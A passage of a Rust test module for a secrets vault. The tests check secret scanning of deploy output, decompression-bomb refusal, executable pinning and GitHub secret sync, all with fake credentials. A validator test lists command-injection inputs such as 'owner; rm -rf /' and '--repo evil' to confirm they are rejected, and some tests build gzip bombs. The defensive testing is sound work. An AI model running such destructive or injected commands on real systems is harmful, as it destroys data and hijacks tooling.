    fn grant_vercel_ops(engine: &mut VaultEngine) {
        engine.set_agent_policies(vec![crate::policy::AgentPolicy {
            name: "test-agent".into(),
            allowed_vaults: crate::policy::AllowedVaults::All,
            allowed_operations: crate::policy::AllowedOperations::List(vec![
                Operation::Write,
                Operation::SecretSync,
            ]),
            roles: Default::default(),
            vault_roles: Default::default(),
            vault_operations: Default::default(),
            sync_rules: test_sync_rules(),
            max_ops_per_minute: 60,
            allowed_sync_keys: None,
            allowed_sync_destinations: None,
            forbid_global_key: false,
            created_at: "2020-01-01T00:00:00Z".into(),
            ..Default::default()
        }]);
    }

    static TEST_COUNTER: AtomicU64 = AtomicU64::new(0);

    /// Temp store directories are removed when the test ends (11.15).
    fn temp_dir() -> crate::test_support::TestDir {
        crate::test_support::test_dir("vaultly-rs-test-")
    }

    fn setup() -> (VaultEngine, crate::test_support::TestDir) {
        let dir = temp_dir();
        let mut engine = VaultEngine::with_dir(None, dir.clone());
        engine.store.init_vault(PASSWORD).unwrap();
        engine.unlock(PASSWORD).unwrap();
        (engine, dir)
    }

    #[tokio::test]
    async fn pages_deploy_refuses_output_containing_any_vault_value() {
        let (mut engine, dir) = setup();
        // Nothing listens here: a deploy that passes the scan fails on the
        // network instead, which distinguishes the two outcomes.
        engine.cf_base = "http://127.0.0.1:9".into();
        engine
            .add_secret(
                "cf-test",
                "CLOUDFLARE_API_TOKEN",
                "fake-deploy-credential",
                CallerContext::owner(),
            )
            .unwrap();
        engine
            .add_secret(
                "cf-test",
                "CLOUDFLARE_ACCOUNT_ID",
                "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
                CallerContext::owner(),
            )
            .unwrap();
        // A value in an UNRELATED vault must still block publication.
        engine
            .add_secret(
                "other",
                "STRIPE_SECRET",
                "sk_live_publication_leak_0001",
                CallerContext::owner(),
            )
            .unwrap();
        let out = dir.join("dist");
        std_fs::create_dir_all(out.join("assets")).unwrap();
        std_fs::write(out.join("index.html"), "<h1>hello</h1>").unwrap();
        let target = DeploymentTarget {
            id: "pages-scan".into(),
            provider: DeploymentProvider::Pages,
            vault: "cf-test".into(),
            account_id: "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa".into(),
            project: "site".into(),
            project_dir: dir.to_string_lossy().into(),
            build_command: "npm run build".into(),
            site_id: None,
            output_dir: "dist".into(),
            branch: None,
            worker_package_deploy: false,
            compatibility_date: None,
            compatibility_flags: Vec::new(),
            config_path: None,
            config_digest: None,
            created_at: "2026-01-01T00:00:00Z".into(),
            allow_create: false,
            pinned_files: Default::default(),
            publish_source_maps: None,
            accepted_migrations: Vec::new(),
        };
        let leaks: Vec<(&str, Vec<u8>)> = vec![
            (
                "assets/app.js",
                b"const k=\"sk_live_publication_leak_0001\";".to_vec(),
            ),
            (
                "assets/app.js.map",
                base64::engine::general_purpose::STANDARD
                    .encode("svc:sk_live_publication_leak_0001")
                    .into_bytes(),
            ),
            (
                "_headers",
                b"/*\n  X-Key: sk_live_publication_leak_0001\n".to_vec(),
            ),
            (
                "_worker.js",
                b"export default {k:'sk_live_publication_leak_0001'}".to_vec(),
            ),
        ];
        for (rel, bytes) in &leaks {
            std_fs::write(out.join(rel), bytes).unwrap();
            let err = engine
                .deploy_pages_files(&target, &out, DeployOptions::default(), &agent_ctx())
                .await
                .unwrap_err()
                .to_string();
            assert!(err.contains("refused"), "{rel}: {err}");
            assert!(!err.contains("sk_live"), "{err}");
            assert!(!err.contains("STRIPE_SECRET"), "{err}");
            assert!(!err.contains(rel.trim_start_matches('_')), "{err}");
            std_fs::remove_file(out.join(rel)).unwrap();
        }
        let audit = std_fs::read_to_string(engine.store.audit_log_path()).unwrap();
        assert!(audit.contains("reason=secret_in_output files=1"), "{audit}");
        assert!(!audit.contains("app.js"), "{audit}");
        assert!(!audit.contains("sk_live"), "{audit}");

        // Clean output passes the scan and reaches the (absent) network.
        let err = engine
            .deploy_pages_files(&target, &out, DeployOptions::default(), &agent_ctx())
            .await
            .unwrap_err()
            .to_string();
        assert!(!err.contains("refused"), "{err}");
    }

    /// Minimal Brotli encoder for tests: uncompressed meta-blocks only.
    fn brotli_stored(data: &[u8]) -> Vec<u8> {
        struct Bits {
            out: Vec<u8>,
            acc: u64,
            n: u32,
        }
        impl Bits {
            fn put(&mut self, value: u64, bits: u32) {
                self.acc |= value << self.n;
                self.n += bits;
                while self.n >= 8 {
                    self.out.push(self.acc as u8);
                    self.acc >>= 8;
                    self.n -= 8;
                }
            }
            fn align(&mut self) {
                if self.n > 0 {
                    self.put(0, 8 - self.n);
                }
            }
        }
        let mut w = Bits {
            out: Vec::new(),
            acc: 0,
            n: 0,
        };
        w.put(0, 1); // WBITS = 16
        for chunk in data.chunks(65536) {
            w.put(0, 1); // ISLAST = 0
            w.put(0, 2); // MNIBBLES = 4
            w.put(chunk.len() as u64 - 1, 16); // MLEN - 1
            w.put(1, 1); // ISUNCOMPRESSED
            w.align();
            w.out.extend_from_slice(chunk);
        }
        w.put(1, 1); // ISLAST
        w.put(1, 1); // ISLASTEMPTY
        w.align();
        w.out
    }

    fn gzip(data: &[u8]) -> Vec<u8> {
        use std::io::Write as _;
        let mut enc = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::best());
        enc.write_all(data).unwrap();
        enc.finish().unwrap()
    }

    #[test]
    fn compressed_assets_are_scanned_and_bombs_refused() {
        let secret = "sk_live_compressed_leak_0042";
        let detector = SecretDetector::new(&[secret]);
        let leak = format!("const k=\"{secret}\";");
        assert_eq!(
            decompress_capped(AssetCompression::Brotli, &brotli_stored(b"hello"), 1024),
            Decompressed::Bytes(b"hello".to_vec())
        );
        for (name, bytes) in [
            ("assets/app.js.gz", gzip(leak.as_bytes())),
            ("assets/app.js.br", brotli_stored(leak.as_bytes())),
            // gzip content under a name that does not say so (magic bytes).
            ("assets/app.js", gzip(leak.as_bytes())),
        ] {
            assert_eq!(
                scan_published_asset(&detector, name, &bytes, 1 << 20),
                Some(ScanFinding::StoredValue),
                "{name}"
            );
        }
        for (name, bytes) in [
            ("assets/app.js.gz", gzip(b"console.log(1)")),
            ("assets/app.js.br", brotli_stored(b"console.log(1)")),
            ("img.png", b"\x89PNG\r\n".to_vec()),
        ] {
            assert_eq!(
                scan_published_asset(&detector, name, &bytes, 1 << 20),
                None,
                "{name}"
            );
        }
        // Decompression bombs and over-cap assets are refusals, not skips.
        let zeros = vec![0u8; 256 * 1024];
        let bomb = gzip(&zeros);
        assert!(bomb.len() < 4096, "{}", bomb.len());
        assert_eq!(
            scan_published_asset(&detector, "big.js.gz", &bomb, 64 * 1024),
            Some(ScanFinding::DecompressionLimit)
        );
        assert_eq!(
            scan_published_asset(&detector, "big.js", &bomb, 64 * 1024),
            Some(ScanFinding::DecompressionLimit)
        );
        assert_eq!(
            scan_published_asset(&detector, "big.js.br", &brotli_stored(&zeros), 64 * 1024),
            Some(ScanFinding::DecompressionLimit)
        );
        // A secret past the cap is still caught as a refusal.
        let mut padded = zeros.clone();
        padded.extend_from_slice(leak.as_bytes());
        assert_eq!(
            scan_published_asset(&detector, "late.js.gz", &gzip(&padded), 64 * 1024),
            Some(ScanFinding::DecompressionLimit)
        );
        // A named compressed asset that does not decode cannot be scanned.
        assert_eq!(
            scan_published_asset(&detector, "broken.css.gz", b"not gzip at all", 1 << 20),
            Some(ScanFinding::Undecodable)
        );
        assert_eq!(
            scan_published_asset(&detector, "broken.css.br", b"\xff\xff\xff\xff", 1 << 20),
            Some(ScanFinding::Undecodable)
        );
        // Truncated gzip under a gzip name is undecodable; the same bytes
        // without the name are ordinary content (scanned raw only).
        let mut truncated = gzip(b"console.log(2)");
        truncated.truncate(12);
        assert_eq!(
            scan_published_asset(&detector, "t.js.gz", &truncated, 1 << 20),
            Some(ScanFinding::Undecodable)
        );
        assert_eq!(
            scan_published_asset(&detector, "t.bin", &truncated, 1 << 20),
            None
        );
    }

    #[test]
    fn source_maps_are_recognized_and_skipped_on_request() {
        for name in ["a.js.map", "x/B.CSS.MAP", "a.js.map.gz", "a.js.map.br"] {
            assert!(is_source_map(name), "{name}");
        }
        for name in ["map", "sitemap.xml", "a.mapper.js", "a.js.gz"] {
            assert!(!is_source_map(name), "{name}");
        }
        let dir = tempfile::tempdir().unwrap();
        fs::write(dir.path().join("app.js"), b"1").unwrap();
        fs::write(dir.path().join("app.js.map"), b"{}").unwrap();
        fs::write(dir.path().join("app.js.map.gz"), gzip(b"{}")).unwrap();
        let (files, skipped) =
            collect_deploy_files(dir.path(), false, true, pages_asset_ignored).unwrap();
        assert_eq!(skipped, 2);
        assert_eq!(
            files
                .iter()
                .map(|f| f.relative.as_str())
                .collect::<Vec<_>>(),
            vec!["app.js"]
        );
        let (files, skipped) =
            collect_deploy_files(dir.path(), false, false, pages_asset_ignored).unwrap();
        assert_eq!((files.len(), skipped), (3, 0));
    }

    #[tokio::test]
    async fn pages_scan_names_assets_to_the_owner_only_and_allows_an_owner_override() {
        let (mut engine, dir) = setup();
        engine.cf_base = "http://127.0.0.1:9".into();
        for (name, value) in [
            ("CLOUDFLARE_API_TOKEN", "fake-deploy-credential"),
            ("CLOUDFLARE_ACCOUNT_ID", "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"),
        ] {
            engine
                .add_secret("cf-test", name, value, CallerContext::owner())
                .unwrap();
        }
        engine
            .add_secret(
                "other",
                "STRIPE_SECRET",
                "sk_live_publication_leak_0002",
                CallerContext::owner(),
            )
            .unwrap();
        let out = dir.join("dist");
        std_fs::create_dir_all(out.join("assets")).unwrap();
        std_fs::write(out.join("index.html"), "<h1>hello</h1>").unwrap();
        std_fs::write(
            out.join("assets/app.js.gz"),
            gzip(b"const k='sk_live_publication_leak_0002';"),
        )
        .unwrap();
        let mut target = DeploymentTarget {
            id: "pages-owner".into(),
            provider: DeploymentProvider::Pages,
            vault: "cf-test".into(),
            account_id: "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa".into(),
            project: "site".into(),
            project_dir: dir.to_string_lossy().into(),
            build_command: "npm run build".into(),
            site_id: None,
            output_dir: "dist".into(),
            branch: None,
            worker_package_deploy: false,
            compatibility_date: None,
            compatibility_flags: Vec::new(),
            config_path: None,
            config_digest: None,
            created_at: "2026-01-01T00:00:00Z".into(),
            allow_create: false,
            pinned_files: Default::default(),
            publish_source_maps: Some(false),
            accepted_migrations: Vec::new(),
        };
        // Agent: fixed message, no path.
        let err = engine
            .deploy_pages_files(&target, &out, DeployOptions::default(), &agent_ctx())
            .await
            .unwrap_err()
            .to_string();
        assert!(err.contains("refused"), "{err}");
        assert!(!err.contains("app.js"), "{err}");
        // Agents cannot ask for the override at all.
        let err = engine
            .deploy_target_with(
                &target,
                DeployOptions {
                    allow_secret_in_output: true,
                },
                &agent_ctx(),
            )
            .await
            .unwrap_err()
            .to_string();
        assert!(err.contains("Only the owner"), "{err}");
        // Owner: the flagged path and the override hint, never the value.
        let err = engine
            .deploy_pages_files(
                &target,
                &out,
                DeployOptions::default(),
                CallerContext::owner(),
            )
            .await
            .unwrap_err()
            .to_string();
        assert!(
            err.contains("assets/app.js.gz (contains a stored value)"),
            "{err}"
        );
        assert!(err.contains("--allow-secret-in-output"), "{err}");
        assert!(!err.contains("sk_live"), "{err}");
        // A decompression bomb is named to the owner as unscannable.
        std_fs::remove_file(out.join("assets/app.js.gz")).unwrap();
        // 65 concatenated gzip members of 1 MiB each: a ~65 KiB file that
        // expands past the 64 MiB scan limit.
        let member = gzip(&vec![0u8; 1024 * 1024]);
        std_fs::write(out.join("assets/big.js.gz"), member.repeat(65)).unwrap();
        std_fs::write(out.join("assets/broken.css.gz"), b"nope").unwrap();
        let err = engine
            .deploy_pages_files(&target, &out, DeployOptions::default(), &agent_ctx())
            .await
            .unwrap_err()
            .to_string();
        assert!(err.contains("could not be scanned"), "{err}");
        assert!(!err.contains("broken"), "{err}");
        let err = engine
            .deploy_pages_files(
                &target,
                &out,
                DeployOptions::default(),
                CallerContext::owner(),
            )
            .await
            .unwrap_err()
            .to_string();
        assert!(
            err.contains("assets/broken.css.gz (does not decompress)"),
            "{err}"
        );
        assert!(
            err.contains("assets/big.js.gz (expands beyond the scan limit)"),
            "{err}"
        );
        // The owner override publishes anyway (here: reaches the absent
        // network) and is audited without paths.
        let err = engine
            .deploy_pages_files(
                &target,
                &out,
                DeployOptions {
                    allow_secret_in_output: true,
                },
                CallerContext::owner(),
            )
            .await
            .unwrap_err()
            .to_string();
        assert!(!err.contains("refused"), "{err}");
        let audit = std_fs::read_to_string(engine.store.audit_log_path()).unwrap();
        assert!(
            audit.contains("status=override reason=secret_in_output"),
            "{audit}"
        );
        assert!(!audit.contains("broken.css"), "{audit}");
        std_fs::remove_file(out.join("assets/broken.css.gz")).unwrap();
        std_fs::remove_file(out.join("assets/big.js.gz")).unwrap();

        // Source maps: skipped (and so never scanned) unless opted in.
        std_fs::write(
            out.join("assets/app.js.map"),
            b"{\"sourcesContent\":[\"sk_live_publication_leak_0002\"]}",
        )
        .unwrap();
        let err = engine
            .deploy_pages_files(&target, &out, DeployOptions::default(), &agent_ctx())
            .await
            .unwrap_err()
            .to_string();
        assert!(!err.contains("refused"), "{err}");
        let audit = std_fs::read_to_string(engine.store.audit_log_path()).unwrap();
        assert!(audit.contains("skipped_source_maps=1"), "{audit}");
        target.publish_source_maps = Some(true);
        let err = engine
            .deploy_pages_files(&target, &out, DeployOptions::default(), &agent_ctx())
            .await
            .unwrap_err()
            .to_string();
        assert!(err.contains("refused"), "{err}");
    }

    #[tokio::test]
    async fn source_map_setting_is_owner_only() {
        let (mut engine, dir) = setup();
        let target = DeploymentTarget {
            id: "maps".into(),
            provider: DeploymentProvider::Pages,
            vault: "cf-test".into(),
            account_id: "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa".into(),
            project: "site".into(),
            project_dir: dir.to_string_lossy().into(),
            build_command: "npm run build".into(),
            site_id: None,
            output_dir: "dist".into(),
            branch: None,
            worker_package_deploy: false,
            compatibility_date: None,
            compatibility_flags: Vec::new(),
            config_path: None,
            config_digest: None,
            created_at: "2026-01-01T00:00:00Z".into(),
            allow_create: false,
            pinned_files: Default::default(),
            publish_source_maps: None,
            accepted_migrations: Vec::new(),
        };
        assert!(
            target.publishes_source_maps(),
            "legacy targets keep publishing"
        );
        engine
            .add_deployment_target(&target, CallerContext::owner())
            .unwrap();
        assert!(engine
            .set_target_source_maps("maps", true, &agent_ctx())
            .is_err());
        let updated = engine
            .set_target_source_maps("maps", false, CallerContext::owner())
            .unwrap();
        assert_eq!(updated.publish_source_maps, Some(false));
        assert!(!engine.store.load_deployment_targets().unwrap()[0].publishes_source_maps());
        assert!(engine
            .set_target_source_maps("nope", true, CallerContext::owner())
            .is_err());
    }

    #[test]
    fn failure_output_detail_combines_both_streams() {
        let detail = failure_output_detail("guard refused: pending migrations", "npm ERR! exit 1");
        assert!(detail.contains("stdout: guard refused: pending migrations"));
        assert!(detail.contains("stderr: npm ERR! exit 1"));
    }

    #[test]
    fn failure_output_detail_skips_empty_streams() {
        assert_eq!(failure_output_detail("", ""), "No output returned");
        assert_eq!(
            failure_output_detail("only stdout", "  \n "),
            "stdout: only stdout"
        );
    }

    #[test]
    fn failure_output_detail_tails_long_output() {
        let long = "x".repeat(FAILURE_OUTPUT_CHARS + 100);
        let detail = failure_output_detail(&long, "");
        assert!(!detail.contains(&"x".repeat(FAILURE_OUTPUT_CHARS + 1)));
        assert!(detail.len() < "stdout: ".len() + FAILURE_OUTPUT_CHARS + 16);
    }

    #[test]
    fn github_sync_rejects_malformed_names() {
        for repo in [
            "",
            "no-slash",
            "/noname",
            "owner/",
            "owner/repo/extra",
            "owner; rm -rf /",
            "owner/repo --repo evil",
            "https://github.com/owner/repo",
        ] {
            assert!(
                VaultEngine::validate_github_repo(repo).is_err(),
                "repo accepted: {repo}"
            );
        }
        for name in [
            "",
            "lowercase",
            "WITH-DASH",
            "WITH SPACE",
            "NAME;",
            "A".repeat(65).as_str(),
        ] {
            assert!(
                VaultEngine::validate_github_secret_name(name).is_err(),
                "secret accepted: {name}"
            );
        }
        assert!(VaultEngine::validate_github_repo("GATE-And-Tech/gate-2027-website").is_ok());
        assert!(VaultEngine::validate_github_secret_name("CLOUDFLARE_API_TOKEN").is_ok());
        for env in ["", "has space", "semi;colon", "a".repeat(101).as_str()] {
            assert!(
                VaultEngine::validate_github_env(env).is_err(),
                "env accepted: {env}"
            );
        }
        assert!(VaultEngine::validate_github_env("production").is_ok());
    }

    #[tokio::test]
    async fn credential_executables_are_pinned_by_the_owner_and_enforced_for_agents() {
        use std::os::unix::fs::PermissionsExt;
        let (mut engine, dir) = setup();
        let bindir = dir.join("pinbin");
        std_fs::create_dir_all(&bindir).unwrap();
        let tool = bindir.join("vaultly-pin-tool");
        std_fs::write(&tool, "#!/usr/bin/env sh\necho ok\n").unwrap();
        std_fs::set_permissions(&tool, std_fs::Permissions::from_mode(0o755)).unwrap();
        engine.trusted_extra_dirs = vec![bindir.clone()];
        let cmd = "vaultly-pin-tool";

        // Unpinned: allowed (existing setups keep working), but audited.
        engine.enforce_executable_pins(cmd, &agent_ctx()).unwrap();
        let audit = std_fs::read_to_string(engine.store.audit_log_path()).unwrap();
        assert!(
            audit.contains("status=unpinned command=vaultly-pin-tool"),
            "{audit}"
        );

        // Only the owner pins.
        assert!(engine
            .pin_executables(&[cmd.to_string()], &agent_ctx())
            .is_err());
        let (pins, skipped) = engine
            .pin_executables(
                &[cmd.to_string(), "vaultly-no-such-tool".to_string()],
                CallerContext::owner(),
            )
            .unwrap();
        assert_eq!(skipped.len(), 1);
        let names: Vec<&str> = pins.iter().map(|p| p.command.as_str()).collect();
        // The program and its `#!/usr/bin/env sh` interpreter.
        assert_eq!(names, vec!["vaultly-pin-tool", "sh"]);
        engine.enforce_executable_pins(cmd, &agent_ctx()).unwrap();

        // A replaced binary is refused for agents with re-pin instructions;
        // the owner (no agent context) is not blocked.
        std_fs::write(&tool, "#!/usr/bin/env sh\necho swapped\n").unwrap();
        let err = engine
            .enforce_executable_pins(cmd, &agent_ctx())
            .unwrap_err()
            .to_string();
        assert!(err.contains("does not match the owner's pin"), "{err}");
        assert!(
            err.contains("VAULTLY_HUMAN_MODE=1 vaultly target pin"),
            "{err}"
        );
        engine
            .enforce_executable_pins(cmd, CallerContext::owner())
            .unwrap();
        let status = engine.check_executable_pins(&[cmd.to_string()]).unwrap();
        assert!(matches!(
            status[0].2,
            crate::exec_pins::PinStatus::Mismatch { .. }
        ));
        let audit = std_fs::read_to_string(engine.store.audit_log_path()).unwrap();
        assert!(audit.contains("reason=mismatch"), "{audit}");

        // The owner re-pins after review; the agent may run it again.
        engine
            .pin_executables(&[cmd.to_string()], CallerContext::owner())
            .unwrap();
        engine.enforce_executable_pins(cmd, &agent_ctx()).unwrap();

        // A master-password change re-seals the pins.
        engine.rekey(PASSWORD, "rotated-master-password").unwrap();
        engine.enforce_executable_pins(cmd, &agent_ctx()).unwrap();

        // A pin file edited without the master key refuses agents.
        let path = crate::exec_pins::pins_path(engine.store.dir());
        let raw = std_fs::read_to_string(&path).unwrap();
        std_fs::write(&path, raw.replace("\"sh\"", "\"bash\"")).unwrap();
        let err = engine
            .enforce_executable_pins(cmd, &agent_ctx())
            .unwrap_err()
            .to_string();
        assert!(err.contains("does not verify"), "{err}");
    }

    #[tokio::test]
    async fn github_sync_failure_outcome_records_the_exit_code() {
        use std::os::unix::fs::PermissionsExt;
        let (mut engine, dir) = setup();
        grant_op(&mut engine, Operation::GithubSync);
        let fake_value = "gh-sync-failing-token-abcdef123456";
        engine
            .add_secret(
                "cf-test",
                "CLOUDFLARE_API_TOKEN",
                fake_value,
                CallerContext::owner(),
            )
            .unwrap();
        let bindir = dir.join("bin");
        std_fs::create_dir_all(&bindir).unwrap();
        std_fs::write(bindir.join("gh"), "#!/bin/sh\ncat >/dev/null\nexit 3\n").unwrap();
        std_fs::set_permissions(bindir.join("gh"), std_fs::Permissions::from_mode(0o755)).unwrap();
        // Hermetic: the fake `gh` wins over any system one.
        engine.trusted_system_dirs = Vec::new();
        engine.trusted_extra_dirs = vec![bindir, PathBuf::from("/usr/bin"), PathBuf::from("/bin")];
        let result = engine
            .sync_github_secret(
                "cf-test",
                "CLOUDFLARE_API_TOKEN",
                "owner/repo",
                "CLOUDFLARE_API_TOKEN",
                None,
                &agent_ctx(),
            )
            .await;
        assert!(result.is_err());
        let audit = std_fs::read_to_string(engine.store.audit_log_path()).unwrap();
        assert!(audit.contains("\"GITHUB_SYNC\""), "{audit}");
        assert!(audit.contains("status=failed exit=3"), "{audit}");
        assert!(!audit.contains(fake_value));
    }

    #[tokio::test]
    async fn github_sync_copies_value_without_exposing_it() {
        use std::os::unix::fs::PermissionsExt;
        let (mut engine, dir) = setup();
        grant_op(&mut engine, Operation::GithubSync);
        let fake_value = "gh-sync-fake-cloudflare-token-abcdef123456";
        engine
            .add_secret(
                "cf-test",
                "CLOUDFLARE_API_TOKEN",
                fake_value,
                CallerContext::owner(),
            )
            .unwrap();
        // Hermetic `gh`: resolved from an engine-local extra directory, so
        // the process-global PATH that parallel tests read is never touched.
        let bindir = dir.join("bin");
        std_fs::create_dir_all(&bindir).unwrap();
        let marker = dir.join("synced-body");
        let argmarker = dir.join("synced-args");
        let argvmarker = dir.join("synced-argv");
        std_fs::write(
            bindir.join("gh"),
            format!(
                "#!/bin/sh\ncat > '{}'\nprintf '%s|%s' \"$3\" \"$5\" > '{}'\nprintf '%s' \"$*\" > '{}'\n",
                marker.display(),
                argmarker.display(),
                argvmarker.display()
            ),
        )
        .unwrap();
        std_fs::set_permissions(bindir.join("gh"), std_fs::Permissions::from_mode(0o755)).unwrap();
        // Production resolution searches the system directories first, where
        // a real `gh` may be installed: the fixture replaces them, keeping
        // /usr/bin and /bin after the fake for the script's own `cat`.
        engine.trusted_system_dirs = Vec::new();
        engine.trusted_extra_dirs = vec![bindir, PathBuf::from("/usr/bin"), PathBuf::from("/bin")];
        let status = engine
            .sync_github_secret(
                "cf-test",
                "CLOUDFLARE_API_TOKEN",
                "owner/repo",
                "CLOUDFLARE_API_TOKEN",
                None,
                &agent_ctx(),
            )
            .await;
        let status = status.unwrap();
        // Status carries names only.
        assert!(status.contains("owner/repo"));
        assert!(!status.contains(fake_value));
        // Environment-scoped sync passes --env through to gh.
        engine
            .sync_github_secret(
                "cf-test",
                "CLOUDFLARE_API_TOKEN",
                "owner/repo",
                "CLOUDFLARE_API_TOKEN",
                Some("production"),
                &agent_ctx(),
            )
            .await
            .unwrap();
        // The value reached `gh` stdin byte-for-byte and was not placed in
        // the child environment.
        assert_eq!(std_fs::read_to_string(&marker).unwrap(), fake_value);
        assert_eq!(
            std_fs::read_to_string(&argmarker).unwrap(),
            "CLOUDFLARE_API_TOKEN|owner/repo"
        );
        let audit = std_fs::read_to_string(engine.store.audit_log_path()).unwrap();
        assert!(audit.contains("GITHUB_SYNC"));
        // 5.25: the outcome is recorded after the call, never the value.
        assert!(audit.contains("GITHUB_SYNC_RESULT"), "{audit}");
        assert!(audit.contains("status=success exit=0"), "{audit}");
        assert!(!audit.contains(fake_value));
        let argv = std_fs::read_to_string(&argvmarker).unwrap();
        assert!(argv.contains("--env production"), "argv was: {argv}");
    }

    #[tokio::test]
    async fn sync_destination_allowlist_blocks_unlisted_repo() {
        let (mut engine, _dir) = setup();
        engine.set_agent_policies(vec![crate::policy::AgentPolicy {
            name: "test-agent".into(),
            allowed_vaults: crate::policy::AllowedVaults::All,
            allowed_operations: crate::policy::AllowedOperations::List(vec![Operation::GithubSync]),
            allowed_sync_keys: Some(vec!["CLOUDFLARE_API_TOKEN".into()]),
            allowed_sync_destinations: Some(vec!["owner/allowed".into()]),
            roles: Default::default(),
            vault_roles: Default::default(),
            vault_operations: Default::default(),
            // A matching rule exists; the legacy destination list still narrows.
            sync_rules: vec![crate::policy::SyncRule {
                vault: "cf-test".into(),
                key: "CLOUDFLARE_API_TOKEN".into(),
                destination: "owner/other".into(),
                name: Some("TOKEN".into()),
                environment: None,
                team: None,
            }],
            max_ops_per_minute: 60,
            forbid_global_key: false,
            created_at: "2020-01-01T00:00:00Z".into(),
            ..Default::default()
        }]);
        engine
            .add_secret(
                "cf-test",
                "CLOUDFLARE_API_TOKEN",
                "v",
                CallerContext::owner(),
            )
            .unwrap();
        let err = engine
            .sync_github_secret(
                "cf-test",
                "CLOUDFLARE_API_TOKEN",
                "owner/other",
                "TOKEN",
                None,
                &agent_ctx(),
            )
            .await
            .unwrap_err()
            .to_string();
        assert!(err.contains("no sync rule"), "{err}");
    }

    #[tokio::test]
    async fn github_sync_missing_key_reports_names_only() {
        let (mut engine, _dir) = setup();
        grant_op(&mut engine, Operation::GithubSync);
        engine
            .add_secret("cf-test", "OTHER_KEY", "v", CallerContext::owner())
            .unwrap();
        let err = engine
            .sync_github_secret(
                "cf-test",
                "NOPE",
                "owner/repo",
                "CLOUDFLARE_API_TOKEN",
                None,
                &agent_ctx(),
            )
            .await
            .unwrap_err()
            .to_string();
        assert!(err.contains("NOPE"));
        assert!(err.contains("cf-test"));
    }

    #[tokio::test]
    async fn engine_meta_reports_expiry_and_timestamps() {
        let (mut engine, _dir) = setup();
        let past = "2020-01-01T00:00:00Z".to_string();
        engine
            .add_secret_with_expiry("github", "OLD", "v", Some(&past), &agent_ctx())
            .unwrap();
        engine
            .add_secret("github", "FRESH", "v", &agent_ctx())
            .unwrap();

        let meta = engine.secret_meta("github", "OLD", &agent_ctx()).unwrap();
        assert!(meta.expired, "past expiry must report expired=true");
        // Expiries are normalized to UTC milliseconds on write.
        assert_eq!(meta.expires_at.as_deref(), Some("2020-01-01T00:00:00.000Z"));
        assert!(!meta.unknown_timestamps);
        assert!(!meta.created_at.is_empty());

        let fresh = engine.secret_meta("github", "FRESH", &agent_ctx()).unwrap();
        assert!(!fresh.expired);
        assert!(fresh.expires_at.is_none());

        // list_keys_meta covers both, sorted by key, values never included.
        let all = engine.list_keys_meta("github", &agent_ctx()).unwrap();
        let names: Vec<&str> = all.iter().map(|m| m.key.as_str()).collect();
        assert_eq!(names, vec!["FRESH", "OLD"]);
        assert!(!all[0].expired);
        assert!(all[1].expired);
    }

    #[tokio::test]
    async fn expired_keys_lists_only_expired_secrets_v2() {
        let (mut engine, _dir) = setup();
        let past = "2020-01-01T00:00:00Z".to_string();
        engine
            .add_secret_with_expiry("github", "OLD", "v", Some(&past), &agent_ctx())
            .unwrap();
        engine
            .add_secret("github", "FRESH", "v", &agent_ctx())
            .unwrap();
        engine
            .add_secret_with_expiry("github", "GONE", "v", Some(&past), &agent_ctx())
            .unwrap();

        let expired = engine.expired_keys("github", &agent_ctx()).unwrap();
        assert_eq!(expired, vec!["GONE", "OLD"], "only expired keys, sorted");

        // Rotating (overwriting with a fresh, non-expiring value) clears the
        // expired state for the rotated key.
        let new_value = crate::generate::generate_secret(16, false);
        engine
            .add_secret_with_expiry("github", "OLD", &new_value, None, &agent_ctx())
            .unwrap();
        let expired = engine.expired_keys("github", &agent_ctx()).unwrap();
        assert_eq!(expired, vec!["GONE"], "rotated key no longer expired");
    }

    #[tokio::test]
    async fn rotate_secret_never_upserts_and_carries_the_lifetime_forward() {
        use crate::vault::RotationExpiry;
        let (mut engine, _dir) = setup();
        let ctx = agent_ctx();
        engine
            .add_secret("svc", "TOKEN", "old-value", &ctx)
            .unwrap();

        // Missing key or vault: an error, and nothing is created.
        let err = engine
            .rotate_secret("svc", "TOKNE", "x", &RotationExpiry::CarryForward, &ctx)
            .unwrap_err();
        assert!(matches!(err, VaultError::SecretNotFound(_, _)), "{err}");
        let err = engine
            .rotate_secret("nope", "TOKEN", "x", &RotationExpiry::CarryForward, &ctx)
            .unwrap_err();
        assert!(matches!(err, VaultError::VaultNotFound(_)), "{err}");
        assert_eq!(engine.list_keys("svc", &ctx).unwrap(), vec!["TOKEN"]);
        assert!(!engine.store.list_vaults().contains(&"nope".to_string()));

        // No expiry stays no expiry; the old value is kept in history.
        let expiry = engine
            .rotate_secret(
                "svc",
                "TOKEN",
                "new-value",
                &RotationExpiry::CarryForward,
                &ctx,
            )
            .unwrap();
        assert_eq!(expiry, None);
        assert_eq!(
            engine
                .secret_history("svc", "TOKEN", CallerContext::owner())
                .unwrap()
                .len(),
            1
        );

        // A 30-day lifetime is carried forward from now.
        let now = chrono::Utc::now();
        let in_30 = (now + chrono::TimeDelta::days(30))
            .to_rfc3339_opts(chrono::SecondsFormat::Millis, true);
        engine
            .add_secret_with_expiry("svc", "TTL", "a", Some(&in_30), &ctx)
            .unwrap();
        let carried = engine
            .rotate_secret("svc", "TTL", "b", &RotationExpiry::CarryForward, &ctx)
            .unwrap()
            .expect("expiry carried forward");
        let carried = chrono::DateTime::parse_from_rfc3339(&carried).unwrap();
        let days = (carried.with_timezone(&chrono::Utc) - now).num_hours();
        assert!((30 * 24 - 1..=30 * 24 + 1).contains(&days), "{days}h");

        // A backdated expiry has no lifetime to carry: the caller must choose.
        engine
            .add_secret_with_expiry("svc", "OLD", "a", Some("2000-01-01T00:00:00Z"), &ctx)
            .unwrap();
        let err = engine
            .rotate_secret("svc", "OLD", "b", &RotationExpiry::CarryForward, &ctx)
            .unwrap_err();
        assert!(matches!(err, VaultError::InvalidRequest(_)), "{err}");
        assert_eq!(
            engine
                .rotate_secret("svc", "OLD", "b", &RotationExpiry::Clear, &ctx)
                .unwrap(),
            None
        );

        // Audited as ROTATE.
        let log = engine.get_audit_log(100).join("\n");
        assert!(log.contains("\"action\":\"ROTATE\""), "{log}");
    }

    #[tokio::test]
    async fn import_keeps_overwritten_values_in_history() {
        let (mut engine, _dir) = setup();
        engine
            .add_secret("imp", "K", "first", CallerContext::owner())
            .unwrap();
        let mut entries = Map::new();
